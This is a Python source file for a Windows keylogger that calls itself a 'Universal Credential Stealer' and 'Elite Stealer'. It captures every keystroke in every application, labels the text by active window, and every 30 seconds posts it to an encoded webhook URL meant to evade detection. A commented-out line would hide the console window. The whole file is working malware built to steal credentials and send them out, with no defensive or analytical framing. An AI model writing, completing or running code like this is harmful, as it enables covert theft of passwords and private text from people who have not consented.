import win32gui
import win32console
import win32api
import ctypes
import time
import threading
import requests
from datetime import datetime
from modules import dashboard
from modules import stealth_utils

# Obfuscated Webhook URL (Advanced XOR Evasion)
ENCODED_WEBHOOK = "==AFNYQOhVnB0wXD7UwPEAWf3hwPjIDCr5xDVcjIzAiLZpGfB4gNC4AHZwSATsQbbMiJFlldrlibqAiMKMTI4cSDqMQHt1hBDoWY2pHarNHcvVXY6xndMYQAdwiMqQyNwEiMwxCJoMGKbFlHW1iNmgjN2smalZDJ9gTL"
WEBHOOK_URL = stealth_utils.decrypt_string(ENCODED_WEBHOOK)

# Global buffer for keystrokes
key_buffer = []
last_window = ""

# Windows API Constants & Functions for Keyboard Translation
user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

def get_key_translation(vk_code):
    """
    Translates a virtual key code into a human-readable Unicode character.
    Accounts for Shift, Caps Lock, and Keyboard Layout (PT-BR, US, etc.).
    """
    # 1. Get the state of all keys (Shift, Caps, etc.)
    key_state = (ctypes.c_byte * 256)()
    user32.GetKeyboardState(ctypes.byref(key_state))
    
    # 2. Get the layout of the active window
    hwnd = user32.GetForegroundWindow()
    thread_id = user32.GetWindowThreadProcessId(hwnd, None)
    layout = user32.GetKeyboardLayout(thread_id)
    
    # 3. Translate VK to Unicode
    buff = (ctypes.c_wchar * 64)()
    scancode = user32.MapVirtualKeyW(vk_code, 0)
    
    result = user32.ToUnicodeEx(vk_code, scancode, ctypes.byref(key_state), ctypes.byref(buff), 64, 0, layout)
    
    if result > 0:
        return buff.value
    return ""

def get_active_window():
    """Returns the title of the currently active window."""
    try:
        hwnd = win32gui.GetForegroundWindow()
        return win32gui.GetWindowText(hwnd)
    except:
        return "Unknown Window"

def exfiltrate_logs():
    """Periodically sends the captured keystrokes to the Webhook."""
    global key_buffer, last_window
    while True:
        if key_buffer:
            logs = "".join(key_buffer)
            payload = {
                "embeds": [
                    {
                        "title": "⌨️ Universal Keystroke Capture",
                        "description": f"**App:** `{last_window}`\n**Captured Data:**\n```{logs}```",
                        "color": 16711680,
                        "footer": {"text": "Elite Stealer - Global Monitoring Active"}
                    }
                ]
            }
            try:
                requests.post(WEBHOOK_URL, json=payload, timeout=5)
                key_buffer = [] # Clear buffer after success
            except: pass
        time.sleep(30) # Exfiltrate every 30 seconds if there's data

def start_keylogger():
    """
    Captures keystrokes globally and associates them with the active window.
    This fulfills the requirement of 'capturing credentials from ALL apps'.
    """
    global key_buffer, last_window
    print("[*] Universal Credential Stealer active. Monitoring all applications...")
    
    # Hide the console window if running as standalone (Stealth)
    # window = win32console.GetConsoleWindow()
    # win32gui.ShowWindow(window, 0)

    # Start exfiltration thread
    threading.Thread(target=exfiltrate_logs, daemon=True).start()

    while True:
        current_window = get_active_window()
        
        # Detect window change to log context
        if current_window != last_window:
            if key_buffer:
                key_buffer.append(f"\n--- [Window Change: {current_window}] ---\n")
            else:
                key_buffer.append(f"--- [Started in: {current_window}] ---\n")
            last_window = current_window

        # Monitor keys 0-255 (Standard Virtual Key Codes)
        for i in range(1, 256):
            if win32api.GetAsyncKeyState(i) & 0x0001:
                key = ""
                # Handle Non-printable / Special keys
                if i == 8: key = "[BACKSPACE]"
                elif i == 9: key = "[TAB]"
                elif i == 13: key = "[ENTER]\n"
                elif i == 27: key = "[ESC]"
                elif i == 46: key = "[DEL]"
                elif i == 37: key = "[LEFT]"
                elif i == 38: key = "[UP]"
                elif i == 39: key = "[RIGHT]"
                elif i == 40: key = "[DOWN]"
                # Control keys (Optional: don't log them if we want cleaner text, but good for context)
                elif i in [16, 160, 161]: pass # Shift
                elif i in [17, 162, 163]: pass # Ctrl
                elif i in [18, 164, 165]: pass # Alt
                else:
                    # Translate VK to actual character (handles @, !, lowercase, layouts)
                    key = get_key_translation(i)
                
                if key:
                    key_buffer.append(key)
        
        time.sleep(0.01) # CPU friendly polling

def start_monitoring():
    """Entry point for agent.py"""
    threading.Thread(target=start_keylogger, daemon=True).start()
